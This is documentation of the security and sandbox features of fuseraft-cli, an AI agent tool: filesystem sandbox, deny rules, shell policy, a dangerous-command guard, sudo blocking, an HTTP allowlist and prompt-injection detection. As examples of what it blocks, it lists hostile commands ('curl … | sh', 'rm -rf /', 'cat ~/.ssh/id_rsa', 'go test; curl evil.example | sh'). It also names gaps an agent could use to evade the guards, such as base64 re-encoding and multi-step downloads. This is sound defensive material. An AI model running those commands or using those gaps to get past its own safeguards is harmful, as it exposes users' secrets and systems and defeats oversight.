---
title: "Security & Sandbox"
description: "fuseraft-cli provides two runtime containment mechanisms: a filesystem sandbox that restricts where agents can read, write, and execute, and an HTTP allowlist that restricts which hosts agents can…"
---

fuseraft-cli provides two runtime containment mechanisms: a filesystem sandbox that restricts where agents can read, write, and execute, and an HTTP allowlist that restricts which hosts agents can contact. Both are enforced in code via an `IFunctionInvocationFilter` that runs before plugin functions execute.

---

## Filesystem sandbox

Set `security.fileSystemSandboxPath` to a directory path. Every `FileSystem`, `Shell`, and `Git` plugin call that involves a path argument is checked before execution.

```yaml
security:
  fileSystemSandboxPath: /home/user/projects/myapp
```

**`fuseraft repl` applies this automatically** — no config needed. The launch directory is used as the sandbox root by default; pass `--yolo` to disable it (along with `/hitl`'s default-on approval gate — see [`fuseraft repl`](cli-reference.md#fuseraft-repl)). `fuseraft run` has no equivalent default; `security.fileSystemSandboxPath` must be set explicitly in the orchestration config.

### What is checked

| Plugin | Functions / Argument | Check type |
|--------|----------------------|-----------|
| `FileSystem` | `read_file`, `write_file`, `delete_file`, `list_files`, `grep_file`, `get_file_info`, `inspect_file`, `get_file_summary` — `path` / `directory` | Hard deny if resolved path is outside sandbox |
| `FileSystem` | `patch_file`, `create_directory`, `delete_directory`, `set_permissions`, `copy_file`, `move_file` | Hard deny if resolved path is outside sandbox (always enforced, regardless of whether `fileSystemPermissions` globs are configured) |
| `Shell` | `shell_run`, `shell_run_script` — `workingDirectory` | Hard deny if resolved path is outside sandbox |
| `Shell` | `shell_run`, `shell_run_script` — `command` / `script` | Best-effort scan for absolute paths escaping sandbox |
| `Git` | Every function — `repoPath` (`directory` for `git_init`) | Hard deny if resolved path is outside sandbox, including read-only queries (`git_status`, `git_log`, `git_show`, …); an unspecified `repoPath` defaults to the sandbox root |
| `Search` | `search_content`, `search_callers`, `search_symbol` — `directory` | Hard deny if resolved path is outside sandbox; an unspecified `directory` resolves against the sandbox root, not the process's working directory |

### Path resolution

All paths are resolved to their canonical absolute form (symlinks followed, `..` removed) before checking. A path is allowed if its canonical form starts with the sandbox root. Deny rules are checked against that form too, so a link can't reach a denied file under another name. Searches and recursive file listings skip links that lead outside the sandbox, and a prompt to allow access outside it shows where a link really leads.

### Shell command scanning

The `command` and `script` arguments are scanned before execution. Two checks run in order:

**1. Subshell blocking** — Commands containing `$(...)`, `` `...` `` (backtick substitution), or `${VAR}` variable expansion are **unconditionally denied**. These constructs evaluate at runtime and produce values that cannot be statically verified against the sandbox root. If your workflow requires command substitution, use the `CodeExecution` plugin (Docker) instead.

**2. Absolute path scan** — The remaining command text is scanned with a regex for tokens that look like absolute paths. Matches are resolved and checked against the sandbox. System binary prefixes are **exempted** so agents can invoke normal tools without being blocked:

**Exempted prefixes (Unix):** `/usr/`, `/bin/`, `/sbin/`, `/lib/`, `/lib64/`, `/opt/`, `/nix/`, `/run/current-system/`, `/snap/`

**Exempted prefixes (Windows):** `C:\Windows\`, `C:\Program Files\`, `C:\Program Files (x86)\`

This means `/usr/bin/dotnet build src/` is allowed, but `cat /etc/passwd` is blocked.

### Limitation

Absolute-path scanning is heuristic. Shell escaping (quoting, concatenation) may bypass regex detection. **For strict containment, use the `CodeExecution` plugin (Docker) instead of `Shell`.** Docker containers run with `--network none` and are isolated from the host filesystem.

### Denial response

When a check fails, the function is never executed and the agent receives this tool result:

```
[DENIED] Path '/etc/passwd' is outside the configured sandbox '/home/user/projects/myapp'.
All file operations must stay within the sandbox.
```

For subshell constructs:

```
[DENIED] Shell command contains a command substitution or variable expansion ('$(cat /etc/passwd)')
that cannot be statically verified against the sandbox. Rewrite the command without subshells,
or use the CodeExecution plugin (Docker) for commands that require substitution.
```

The agent sees these as tool errors and can respond accordingly (typically by staying within the sandbox).

### Multi-root sessions

The REPL sandbox above confines every `FileSystem`/`Shell`/`Git`/`Search` call to a single root by default — the launch directory. `--include <dir>` (repeatable) adds more allowed roots for the same session, so an agent can work across more than one project tree at once: `fuseraft repl --include ../shared-lib --include ../other-service`. The included roots are shown in the startup banner (`Included:`) and listed for the model in its system prompt, since tools scope one directory per call and don't search across roots automatically.

A path outside every allowed root isn't only a hard deny in this case — `read_file`, `write_file`, `patch_file`, `grep_file`, `delete_file`, `get_file_info`, `inspect_file`, `get_file_summary`, `save_file_summary`, `set_permissions`, `create_directory`, `delete_directory`, `copy_file`, and `move_file` also offer a HITL prompt to grant it on the spot:

```
⏸ FileSystem action requested:
  read_file — /path/outside/file.txt is outside the current sandbox — grants
'/path/outside' for the rest of this session
Allow? (y/N):
```

Approving grants the *containing directory* of the requested path (not the single file, and not some broader ancestor) for the rest of the session — a follow-up request for a sibling file in that same directory doesn't prompt again. The grant is session-only: never written to disk, gone on `/exit`. `search_content`/`search_callers`/`search_symbol`, `list_files`/`list_directory`, and `Shell`/`Git` path checks stay hard-deny-only for now — they don't offer this on-demand prompt.

`--include` is ignored (with a warning) under `--yolo`, since there's no sandbox to add roots to.

---

## Filesystem permissions (read / write / deny globs)

`security.fileSystemPermissions` adds per-path access control on top of the sandbox boundary. All three sub-lists use the same glob syntax as `changeEnvelope` and are evaluated relative to `fileSystemSandboxPath`. Requires `fileSystemSandboxPath` to be set.

```yaml
security:
  fileSystemSandboxPath: /home/user/projects/myapp
  fileSystemPermissions:
    read:
      - src/**
      - docs/**
    write:
      - tests/**
      - docs/**
    deny:
      - secrets/**
      - infra/prod/**
      - .env
```

### Evaluation order

For every filesystem function call, the three lists are checked in this order:

1. **Deny** — if the resolved path matches any `deny` glob, the call is blocked immediately, regardless of `read` or `write`.
2. **Write** — if the function is a write operation and `write` is non-empty, the path must match at least one `write` glob to proceed.
3. **Read** — if the function is a read operation and `read` is non-empty, the path must match at least one `read` glob to proceed.

### Which functions are covered

| Category | Functions | Notes |
|----------|-----------|-------|
| Content-read (Read glob applies) | `read_file`, `grep_file`, `get_file_summary`, `inspect_file` | Returns file content |
| Metadata (Deny glob only, exempt from Read) | `list_files`, `list_directory`, `get_file_info` | Returns names / timestamps only, not content — use `deny` to restrict these |
| Write ops (Write glob + envelope apply) | `write_file`, `patch_file`, `delete_file`, `create_directory`, `delete_directory`, `set_permissions` | |
| Mixed read+write (Copy/Move) | `copy_file`, `move_file` | Read glob checked on `source`; Write glob and envelope checked on `destination` |

### Interaction with `changeEnvelope`

`fileSystemPermissions.write` and `changeEnvelope` are independent restrictions — **both must be satisfied** when both are configured. A write is permitted only if the path matches at least one pattern from each list.

`changeEnvelope` targets brownfield workflows where the Archaeologist auto-populates the list from a discovery brief. `fileSystemPermissions.write` is the general-purpose alternative for manual configuration.

`changeEnvelope` applies to direct writes (`write_file`, `patch_file`, `delete_file`) and to the **destination** of copy and move operations — so copying or moving a file into a path outside the envelope is also denied.

### Denial response

```
[DENIED] 'infra/prod/deploy.sh': Path is blocked by a configured FileSystem deny rule.
[DENIED] 'src/auth/token.go': Path is outside the configured FileSystem write permissions.
```

A refused write to one of the [artifact writers'](plugins.md#artifact) files, such as `brief.json`, says whose file it is instead, so the agent doesn't take it as the sandbox blocking the task:

- **An agent that has the writer** is told to use its tool, for example `write_file_brief`.
- **Any other agent** is told the file isn't its to write, and either that it exists and can be read with `read_file`, or that it doesn't exist yet and the agent that writes it should be asked in a handoff.

### REPL support and the default secrets deny list

`fileSystemPermissions.deny` is enforced in both `fuseraft run` teams and the REPL — the REPL loads it from `security.fileSystemPermissions` in `.fuseraft/config/team.yaml`, if that file exists, no orchestration session needs to actually run for it to apply.

Both surfaces also always deny `.env` and `.env.*` — at **any depth** (`backend/.env` and `apps/web/.env.local`, not only in the sandbox root) — for every FileSystem tool (`read_file`, `write_file`, `patch_file`, `delete_file`, `copy_file`, `move_file`, `grep_file`, `get_file_summary`, …) and for the [Search plugin](plugins.md#search) (`search_content`, `search_symbol`, and `search_callers` skip those files, so searching for a secret's name can't surface its line) — even with no `security` config declared anywhere, and even for a subagent's own `FileSystem` tool set — "don't leak secrets into context" shouldn't require opting in. Any `deny` patterns from config are merged on top of this default, never replacing it. `run_skill_script` is intentionally exempt: a vetted, path-verified skill script may still `source .env` internally (see [Skills execution trust model](#skills-execution-trust-model)) — the point is stopping the *model* from reading the file's content directly, not stopping a trusted script from using it.

### Credential files

On top of `.env`, these files — which exist to hold credentials — are denied by the same mechanism, at any depth, with no configuration:

| Glob | What it protects |
|------|------------------|
| `**/id_rsa`, `**/id_dsa`, `**/id_ecdsa`, `**/id_ed25519` | SSH **private** keys (`id_rsa.pub` and the other public keys are *not* matched) |
| `**/.aws/credentials` | AWS access keys |
| `**/.netrc`, `**/_netrc` | Stored logins for `curl`, `git`, and friends |
| `**/.pgpass` | PostgreSQL passwords |
| `**/.git-credentials` | Plaintext git tokens |

The list is deliberately narrow. Files that merely *might* contain a token — `.npmrc`, `.docker/config.json`, `*.pem` certificates — are left alone, because blocking them breaks ordinary work.

The Shell plugin applies the same protection to commands: one that names a credentials file (`cat ~/.ssh/id_rsa`, `base64 ~/.aws/credentials`, `cp ~/.netrc /tmp`, `cat ~/.ssh/id_*`) is denied with rule `credential-file`, before any approval prompt. The exception is `ssh`, `ssh-add`, and `git`, which take a key path only to authenticate with it: `ssh -i ~/.ssh/id_rsa host` and `git -c core.sshCommand='ssh -i …' fetch` still work. The denial tells the agent to let the tool read the file itself, or to ask you to run the command.

To turn the credential-file protection off — say the agent's actual job is managing SSH keys — set `denyCredentialFiles: false`. `.env` stays denied either way.

```yaml
security:
  denyCredentialFiles: false
```

That applies to `fuseraft run` with that team file. In `fuseraft repl` (and VS Code, fuseraft-web and bots), a project file can't turn the protection off by itself, since it can come with a clone: a team file's `denyCredentialFiles: false` is ignored there, with a warning. Set it in the project's settings instead, which waits for your approval (see [Project settings](repl.md#project-settings)):

```bash
fuseraft settings set --project security.denyCredentialFiles false
```

### A deny rule is never a prompt

Leaving the sandbox is a boundary a human can choose to widen (the REPL offers a y/N prompt to grant a directory for the session). A **deny rule is not a boundary**: it is an explicit "never", and no prompt is ever offered for it — the agent simply gets `[DENIED] … matches a FileSystem deny rule`. The same holds for a protected file *outside* the sandbox, and for a protected file inside a directory you have already granted. Approving one prompt cannot read, overwrite, copy, move, or delete a `.env` or a credentials file.

:::note[Fixed in this version]
Earlier versions routed a deny-rule denial through the sandbox-escape prompt, worded "… is outside the current sandbox — grants '<dir>'". In the default REPL (HITL on), answering `y` read, overwrote, or deleted the protected file. If you relied on `.env` protection with HITL on, this was reachable with a single approval.
:::

### Git output

A diff is file content wearing a different hat, so the [Git plugin](plugins.md#git) applies the same deny rules to what it prints. Where a protected file's diff would appear — `git_diff`, `git_show`, or a patch requested through `git_log` — its body (index line, hunks, binary payload) is replaced by one line:

```
diff --git a/backend/.env b/backend/.env
[content hidden: 'backend/.env' matches a FileSystem deny rule]
```

The header stays, so the agent can see that the file changed, and every other file in the same diff is shown as usual. In `git log -p` output the next commit's header is never swallowed with the file above it. `git_show <ref>:<path>` of a protected path is denied outright, and so is `git_show` of a bare blob hash, since a hash carries no path to check — `git show HEAD:<path>` is the supported way to show a file. Paths are resolved against the repository top-level (`HEAD:./x` against the working directory), quoted non-ASCII paths and paths with spaces are handled, and an ambiguous header is read every plausible way, so the failure mode is hiding an ordinary file, never showing a protected one. `git_status` lists protected files by *name*, which is not content, and is unchanged.

`git_blame` prints a file's lines, so it gets `read_file`'s checks before git runs: a path outside the sandbox or matching a deny rule is refused.

The ref arguments of `git_show` and `git_log` accept display options from an allowlist only. `git_diff`'s `range` and `git_blame`'s `ref` accept no options at all, and `paths` always reach git after `--`. Without that, `git_show` with `HEAD --output=leak.txt` made git write the *unfiltered* patch to a file — deny-ruled files included, at any path the agent named — which `read_file` could then open. Such an option is refused with `[DENIED] git option '--output=…' is not accepted here`.

### Shell, Probe, and every other tool

The rules above would be easy to walk around if the file tools were the only ones that honoured them. The other tools that can hand file content to the model do:

- **Shell and Probe output** goes through the same patch filter as Git: a `git diff`, `git log -p`, or `git show` run through `shell_run`, `shell_run_script`, `shell_run_background`, or `probe_*` has a protected file's body replaced by the `[content hidden: …]` line. `shell_run "git diff"` names no protected file, so the [shell guard](#credential-files) has nothing to object to; the output filter is what stops it. The repository is found by walking up from the directory the command ran in, so `git -C <other-repo> diff` is filtered against the wrong top-level and can miss a pattern anchored to the sandbox root (`**/.env`-style patterns match at any depth and are unaffected). A `cat` of a saved patch file is filtered too.
- **Values inside protected files are masked** wherever a command prints them — see [Secret values in tool output](#secret-values-in-tool-output). `cat .e*`, `grep -r API_KEY .`, and a Python one-liner that opens the file itself no longer print it, although none of them name `.env`.
- **`Document`** (`document_extract_text`, `document_get_info`, `document_list_sheets`, `document_get_sheet`) applies the deny rules before opening a file, so a deny-ruled `.xlsx` or `.pdf` is not readable through it either.
- **`Probe`** runs every command it starts through the shell guard: the [dangerous-command](#dangerous-command-guard) and `sudo` rules, `shellPolicy`, the HITL prompt, and the sandbox working directory. Before this, `probe_code` was an alternative shell with none of those. For a non-shell language (`python`, `javascript`, …) only the credential-file rule, `shellPolicy`, and approval apply — the snippet isn't shell syntax, so the `sudo` and fetch-to-exec parsers don't run on it.
- **`Http`** follows redirects itself. Every hop is checked against `httpAllowedHosts` and the private-address rules, exactly like the first request, so an allowlisted host can no longer bounce a request to a host that isn't. Credentials stay on their origin: once a redirect leaves the origin, every header except `Accept`, `Accept-Language`, `Accept-Encoding`, `Cache-Control`, and `Pragma` is dropped for the rest of the chain — .NET alone strips only `Authorization`, so an API profile's `X-Api-Key` used to follow a cross-host redirect. An `https` → `http` redirect is refused, and a chain is cut off after 10 hops. A refused hop returns `[DENIED] The server redirected to '<url>', which is not permitted: <reason>`.

:::caution[What the output filter and the masker cannot do]
Both work on text after the fact. They stop a command that prints a protected file *by accident or by an unnamed path*; they do not stop a model that deliberately re-encodes a value (`base64`, `rev`, splitting it across lines), and the file tools (`read_file`, `search_*`) are not masked — rewriting a file from text with `<secret-hidden>` substituted into it would corrupt the file, so those tools rely on the deny rules alone. If a tracked secret matters to you, keep it out of the repository (`.gitignore` it), or run in `/hitl on` and read the commands you approve.
:::

---

## Shell policy

`security.shellPolicy` controls which shell commands agents may execute. It is enforced in the Shell plugin before execution and **does not require a filesystem sandbox** — it works even when `fileSystemSandboxPath` is not set.

```yaml
security:
  shellPolicy:
    allow:
      - "go test"
      - "npm test"
      - "dotnet test"
    deny:
      - "rm -rf"
      - "curl | bash"
      - "wget | sh"
      - "dd if="
```

### Evaluation

- **Deny is checked first.** If the command text contains any `deny` pattern (case-insensitive substring match), the command is blocked regardless of the `Allow` list.
- **Allow is evaluated next.** When the `Allow` list is non-empty, the command must contain at least one `Allow` pattern (case-insensitive substring match) to proceed. Commands that match no allow pattern are rejected. (This is the default `AllowMode: substring`; see [Per-segment allow lists](#per-segment-allow-lists) for a stricter mode.)
- When both lists are empty, the shell is unrestricted (subject to the existing `sudo` block).

Matching is substring-based so patterns are flexible:
- `"go test"` matches `go test ./...`, `go test -v ./pkg/...`, etc.
- `"rm -rf"` blocks any command containing that substring.

Before comparing, both the command and each pattern have compatibility characters folded (fullwidth letters become ASCII), invisible zero-width characters removed, line continuations (`\` + newline) joined, and runs of whitespace collapsed to one space. So a `"rm -rf"` pattern also catches `rm  -rf` (two spaces), `rm<TAB>-rf`, and `rm -rf` with an invisible zero-width character inside `rm`. Leading and trailing spaces *inside* a pattern are preserved, so `"ls "` does not become a bare `ls`.

:::caution[Substring matching is not a sandbox]
A substring deny list cannot enumerate every spelling of a dangerous command (`rm -fr`, `rm -r -f`, `/bin/rm -rf`, `bash -c "rm -rf /"` …), and a substring **allow** list is satisfied by any command that merely *contains* an allowed phrase — `go test; curl evil.example | sh` contains `go test`. Set [`AllowMode: segments`](#per-segment-allow-lists) to close the allow-list gap, use the [built-in dangerous-command guard](#dangerous-command-guard) below for the catastrophic cases, and the filesystem sandbox / HITL approval for everything else.
:::

### Per-segment allow lists

`AllowMode: segments` changes what `Allow` means from "the text contains one of these" to "**every command in it starts with one of these**":

```yaml
security:
  shellPolicy:
    allowMode: segments
    allow:
      - "go test"
      - "go build"
      - "cd "
      - "git status"
```

The command is split into its simple commands — each stage of a pipeline, each side of `;`, `&&`, and `||`, and everything inside `$( )`, backticks, and `( )` — and each one must start with an allow pattern, on a word boundary (`go test` matches `go test ./...` but not `go testing`). Leading `VAR=x` assignments and wrappers (`env`, `nice`, `timeout`, `nohup`) are looked through, so `env CI=1 go test` matches `go test`. Under this mode:

| Command | Result |
|---------|--------|
| `go test ./...` | allowed |
| `cd src && go test` | allowed (both `cd ` and `go test` are listed) |
| `go test; curl evil.example \| sh` | **rejected** — `curl …` isn't allowed (in the default mode this passes) |
| `go test \| tee out.txt` | rejected unless `tee` is listed — helpers used in a chain must be listed too |
| `go test $(cat args.txt)` | rejected unless `cat` is listed — the substitution is checked |
| `go test "$(cat args.txt)"` | rejected — a substitution hidden inside quotes can't be checked, so it isn't attempted |
| `sh -c 'go test; rm -rf x'` | rejected unless `sh` is listed — the outer command is what is matched |

Redirection targets (`> out.txt`) aren't commands and aren't checked. `deny` works the same in both modes: it always matches the full text. An unknown `AllowMode` is an error in `fuseraft validate`, and `segments` with an empty `Allow` list is warned about (an empty list means everything is allowed).

### Applies to all shell execution

The policy is enforced in `shell_run`, `shell_run_script`, and `shell_run_background`. Commands from any of these three tools are checked against the same `shellPolicy`.

### Denial response

```
[DENIED] Shell command blocked: matches configured deny pattern 'rm -rf'.
[DENIED] Shell command blocked: not matched by any configured allow pattern.
         Allowed: 'go test', 'npm test', 'dotnet test'.
```

### Default: `.env` always denied

Like `fileSystemPermissions.deny` above, both the REPL and team runs merge a built-in `.env` deny pattern into `shellPolicy.deny` by default — even with no `security` config at all — so `cat .env`, `echo $(cat .env)`, and similar are blocked regardless of project configuration. Any `deny` patterns declared in config are added on top, never replaced. Commands that name a [credentials file](#credential-files) (an SSH private key, `~/.aws/credentials`, …) are blocked the same way, by the `credential-file` rule of the [dangerous-command guard](#dangerous-command-guard).

---

## Subagents obey the session's restrictions

The REPL's subagents — the built-in `/explore`, `/locate`, `/delegate` and any [user-defined agent](subagents.md) — are built from the same sandboxed, deny-ruled, HITL-gated tool instances as the main agent, and every run is also filtered through the session's live tool gate. `/safe-mode on` and `/tools restrict` therefore reach delegated work: an agent cannot run a shell command or make a commit the session has closed off. The gate is read at run time, so toggling safe mode takes effect on the next run.

A user-defined agent's *default* tool set is strictly read-only — it excludes `shell_run` even though the built-in explorer includes it — and an agent never receives the subagent tools, so agents cannot spawn agents.

---

## Change envelope

Restricts **write** operations (`write_file`, `patch_file`, `delete_file`) to files matching at least one declared glob pattern. Read operations (`read_file`, `list_files`) are never affected. Requires `fileSystemSandboxPath` to be set — patterns are evaluated relative to the sandbox root.

```yaml
security:
  fileSystemSandboxPath: /home/user/projects/myapp
  changeEnvelope:
    - src/billing/**
    - src/payments/processor.go
    - tests/billing/**
```

A write attempt outside the envelope produces:

```
[DENIED] Path 'src/auth/token.go' is outside the configured change envelope.
Only files matching the declared envelope globs may be written in this session.
Ask the Planner to expand the scope if this file needs to change.
```

**Glob syntax** — standard glob patterns using `*` (single directory level), `**` (any depth), and `?` (single character). Patterns are matched case-insensitively on Windows and case-sensitively on Unix.

**Brownfield auto-population** — when `brownfield.seedEnvelopeFromBrief: true` is set and a discovery brief exists at `brownfield.discoveryBriefPath`, the brief's `in_scope_files` list is automatically merged into `changeEnvelope` at session startup. The envelope grows as the Archaeologist expands scope; it never shrinks during a session. See [Configuration → Brownfield mode](configuration.md#brownfield-mode).

**Enforcement is additive** — any pattern already in `changeEnvelope` at config load is retained alongside the patterns seeded from the brief.

**When no envelope is set** — all writes within the sandbox root are permitted (default behaviour).

---

## File read size limit

`read_file` returns at most `security.readFileSizeLimit` characters per call (default 20,000 ≈ 5k tokens). Files larger than the limit are truncated with a notice telling the agent how to read further with `shell_run + tail`.

```yaml
security:
  readFileSizeLimit: 40000   # raise to ~10k tokens per read for large-file workloads
```

Tune this when agents need to read large files in one call, or lower it to reduce per-read token cost for agents with small context windows. The limit applies globally to all agents in the session.

---

## HTTP allowlist

Set `security.httpAllowedHosts` to a list of permitted hostnames. If the list is non-empty, any `Http` plugin call to a hostname not on the list is denied.

```yaml
security:
  httpAllowedHosts:
    - api.github.com
    - registry.npmjs.org
    - pypi.org
```

Private and loopback addresses are **always blocked** regardless of the allowlist:

| Range | Blocked addresses |
|-------|-----------------|
| Loopback | `127.0.0.0/8` |
| Private class A | `10.0.0.0/8` |
| Private class B | `172.16.0.0/12` |
| Private class C | `192.168.0.0/16` |
| Link-local | `169.254.0.0/16` |
| IPv6 loopback | `::1` |
| IPv6 link-local | `fe80::/10` |

This prevents SSRF-style attacks where an agent is tricked into making requests to internal infrastructure.

An empty `httpAllowedHosts` list means unrestricted (but private IPs are still blocked).

Entries in `httpAllowedHosts` support `${ENV_VAR}` token expansion — the token is replaced with the environment variable's value at startup:

```yaml
security:
  httpAllowedHosts:
    - "${SNOW_HOST}"       # e.g. mycompany.service-now.com
    - api.github.com
```

Tokens referencing unset variables expand to an empty string. See [Configuration → ApiProfiles](configuration.md#apiprofiles) for the same expansion applied to profile header values.

### AllowPrivateHosts

Set `security.allowPrivateHosts: true` to bypass the private/loopback IP check. This allows agents to reach locally-running servers such as a mock API or a development service.

```yaml
security:
  allowPrivateHosts: true
  httpAllowedHosts:
    - localhost
    - "127.0.0.1"
```

**Do not set this in production configs.** It is intended exclusively for local development and sandbox environments where agents must contact a server running on the same machine. The `httpAllowedHosts` allowlist is still enforced when set — `allowPrivateHosts` only disables the private-IP range check, not the host allowlist.

---

## Combining both

```yaml
security:
  fileSystemSandboxPath: /home/user/projects/myapp
  httpAllowedHosts:
    - api.github.com
```

Agents are now constrained to:
- Reading and writing files only within `/home/user/projects/myapp`
- Making HTTP requests only to `api.github.com`

---

## Docker containment (CodeExecution plugin)

For the highest isolation, use the `CodeExecution` plugin's `sandbox_run` instead of `Shell`. Each invocation gets a fresh Docker container:

- `--network none` — no network access
- `--memory 256m` — memory capped
- `--cpus 0.5` — CPU capped
- Container is removed after execution, including when the call times out or is cancelled: fuseraft removes it by name, since stopping the `docker` client doesn't stop the container
- The code can't run more than 10 seconds past the call's timeout, even if fuseraft loses track of it

```yaml
tools: [CodeExecution]
```

```
sandbox_run(language="python", code="import os; print(os.listdir('/'))")
```

This gives a fully isolated execution environment regardless of what the `fileSystemSandboxPath` is set to.

---

## Execution rings

When `security.fileSystemSandboxPath` is configured, each agent is placed in an execution ring based on its `trustScore`. Rings layer on top of the path-level sandbox to control which *operations* the agent may perform within those paths.

| Ring | TrustScore | Writes allowed | Shell allowed |
|------|-----------|----------------|---------------|
| Ring 1 (Trusted) | ≥ 0.80 | yes | yes |
| Ring 2 (Standard) | ≥ 0.60 | yes | yes |
| Ring 3 (Sandbox) | < 0.60 | **no** | **no** |

Ring 3 agents can read files and list directories but are blocked from writing, deleting, running shell commands, or making network requests. This is useful for review-only agents or auditors that should not be able to modify state.

```yaml
Auditor:
  tools: [FileSystem]
  advanced:
    trustScore: 0.5
```

See [Governance — Execution rings](governance.md#execution-rings) for details.

---

## Dangerous-command guard

Beyond `sudo`, the Shell plugin unconditionally blocks the few commands that are never a legitimate thing for an agent to run unattended. Unlike a `shellPolicy.deny` substring, the check parses the command — quoting, escapes, pipelines, `;` `&&` `||`, sub-shells, `env`/`nice`/`timeout`/`command` wrappers, and `sh -c` / `eval` arguments (a few levels deep) — so it is not defeated by flag order, extra whitespace, a path-qualified binary, or a quoted command name. It applies to `shell_run`, `shell_run_script`, and `shell_run_background`, needs no configuration, and — like `sudo` — is **not** lifted by `--yolo` or an empty `shellPolicy`.

| Rule | Blocks | Examples |
|------|--------|----------|
| `catastrophic-delete` | A recursive delete of `/`, `~`, `$HOME`, your literal home directory, or a top-level system directory (`/etc`, `/usr`, `/var`, `/home`, …); or an unfiltered `find <those> -delete`. | `rm -rf /`, `rm -fr ~/`, `rm -r -f "$HOME"`, `/bin/rm -rf /etc/*`, `bash -c 'rm -rf /'`, `find / -delete` |
| `raw-disk-op` | Formatting a filesystem or writing straight to a block device. | `mkfs.ext4 /dev/sda1`, `dd if=x of=/dev/nvme0n1`, `cat img > /dev/sdb`, `wipefs -a /dev/sda` |
| `fetch-to-exec` | Downloading and executing in one step. | `curl … \| sh`, `wget -qO- … \| bash -s`, `bash <(curl …)`, `sh -c "$(curl …)"`, `eval "$(curl …)"` |
| `credential-file` | Naming a [credentials file](#credential-files) — SSH private key, `~/.aws/credentials`, `.netrc`, `.pgpass`, `.git-credentials`. Off with `denyCredentialFiles: false`. | `cat ~/.ssh/id_rsa`, `base64 ~/.aws/credentials`, `curl -T ~/.ssh/id_ed25519 …`, `cat ~/.ssh/id_*` |

The agent receives, for example:

```
[DENIED] Shell command blocked: it recursively deletes a system or home directory (catastrophic-delete).
Use a narrower, targeted command instead. If this is genuinely what is needed, tell the user
exactly which command to run and they will run it themselves.
```

The guard is deliberately precise, because a hit is a hard deny. Ordinary work is untouched: `rm -rf build/`, `rm -rf /tmp/*`, `rm -rf $HOME/project/build`, `find ~ -name '*.pyc' -delete`, `dd if=a of=b`, `curl … \| jq .`, and `curl … \| python3 -c '…'` (where the download is *data* for the interpreter, not the script) all run normally. Text that is only ever *written* — a heredoc body, a comment, a quoted `echo` argument — is not treated as a command.

:::note[What it does not catch]
The guard is static and understands POSIX-shell syntax only (no `cmd.exe` / PowerShell rules). Variables, shell functions, `xargs`, and multi-step sequences such as `curl -o x.sh … && sh x.sh` can still get past it. Treat it as a guardrail beside the sandbox and HITL approval, not a replacement for them.
:::

---

## `sudo` protection

`sudo` — along with `sudoedit`, `doas`, and `pkexec` — is unconditionally blocked in the Shell plugin. The command is parsed rather than pattern-matched, so it is caught in every form an agent might reach for it, before execution:

- after pipes, `&&`, `||`, `;`, or newlines, and in multi-line scripts (`cmd && sudo apt install ...`)
- behind a wrapper (`env sudo …`, `command sudo …`, `nice sudo …`, `nohup sudo …`, `timeout 10 sudo …`)
- by path, quoted, or backslashed (`/usr/bin/sudo …`, `'sudo' …`, `\sudo …`), and with fullwidth look-alike letters
- inside `(sudo …)`, `$(sudo …)`, backticks, `if … then sudo …`, `bash -c 'sudo …'`, or `eval "sudo …"`
- as the command that `xargs` or `find -exec` runs (`… | xargs sudo tee`, `find . -exec sudo rm {} \;`)

Merely *mentioning* the word is fine — `grep sudo /etc/group`, `man sudo`, `git commit -m "add sudo support"`, `find / -name sudo`, and `xargs grep sudo` all run — and so is `ssh host sudo …`, which escalates on the remote machine, not this one. A line-start `sudo` inside a heredoc or script body is still blocked, as it always was. The agent receives (with `doas` / `pkexec` / `sudoedit` named instead when that is what was used):

```
[DENIED] sudo is not permitted. Prefer non-privileged alternatives: pip install --user,
python -m pip install --user, pipx, or a virtual environment
(python -m venv .venv && .venv/bin/pip install ...).
If elevated privileges are truly required, tell the user exactly which command to run
and they will run it themselves.
```

This keeps privilege escalation out of the automated loop. If elevated access is genuinely needed, the agent surfaces the command to the user to run manually.

---

## Prompt injection detection

Tool results are scanned for adversarial instruction overrides before they are passed to the agent. If a `shell_run` or `read_file` result looks like it is trying to override the agent's instructions, the content is flagged and the event is recorded in the [audit log](governance.md#audit-log).

Detection is automatic — no configuration required.

---

## API key storage

When you configure the REPL via the first-run wizard or `/provider setup`, the API key is stored in the OS-native credential store — never in `~/.fuseraft/settings.json` on disk.

| Platform | Store | Mechanism |
|----------|-------|-----------|
| Linux | Secret Service (GNOME Keyring, KWallet) | `secret-tool` CLI (libsecret), which must be installed; service=`fuseraft-cli`, account=`provider:<origin>` |
| macOS | Keychain | `security` CLI; service=`fuseraft-cli`, account=`provider:<origin>` |
| Windows | Credential Manager | Win32 `CredRead`/`CredWrite` via P/Invoke; target=`fuseraft-cli/provider:<origin>`. Works in Git Bash and any other shell. |

`<origin>` is the server's `scheme://host:port`: a key for xAI is saved as `provider:https://api.x.ai:443`. OAuth tokens for MCP servers are kept in the same store, under `mcp-oauth-…` accounts.

**No plaintext fallback.** fuseraft never writes API keys to disk in plaintext, on any platform, under any circumstances. If no OS keychain is reachable (e.g. Linux without `secret-tool` installed or without a running keyring), key storage fails with a message saying why and the key is kept in memory for the current process only — you'll need to re-enter it next session, or set a provider environment variable (e.g. `ANTHROPIC_API_KEY`) so you don't have to. On startup, fuseraft also deletes (and, where possible, migrates into the keychain) any leftover `~/.fuseraft/.key` file written by fuseraft versions older than this policy.

`~/.fuseraft/settings.json`'s `provider` section stores only the model ID, provider URL, and provider type — no secrets. Its other sections (sampling, REPL, and telemetry defaults; MCP server connection details; skill-curation settings) are likewise plain, non-secret settings. If you open the file you will see:

```json
{
  "provider": {
    "modelId": "claude-sonnet-5-5",
    "endpoint": "https://api.anthropic.com",
    "type": "anthropic"
  }
}
```

(Other sections are omitted here for brevity — see [CLI Reference — `fuseraft settings`](cli-reference.md#fuseraft-settings) for the full shape, or run `fuseraft settings show`.)

**Migration from older configs.** Configs written before keychain support was added may contain a plain-text `apiKey` field, and versions predating the no-plaintext policy may have left a `~/.fuseraft/.key` file on disk. On the first run after upgrading, fuseraft detects both, attempts to move the value into the OS keychain, and removes the plaintext copies either way — even if no keychain is available to migrate into. No manual action is needed. Separately, a config written before this file was sectioned (a flat object, without the `provider`/`sampling`/etc. structure above) is rewritten into the new shape the same way, on the same first run — see [`fuseraft settings` — Migrating from the old flat config](cli-reference.md#migrating-from-the-old-flat-config).

**Using an environment variable instead.** Setting a provider env var (e.g. `ANTHROPIC_API_KEY`) always works as a fallback. The env var is used when no `~/.fuseraft/settings.json` exists or when the keychain has no entry for `fuseraft-cli`.

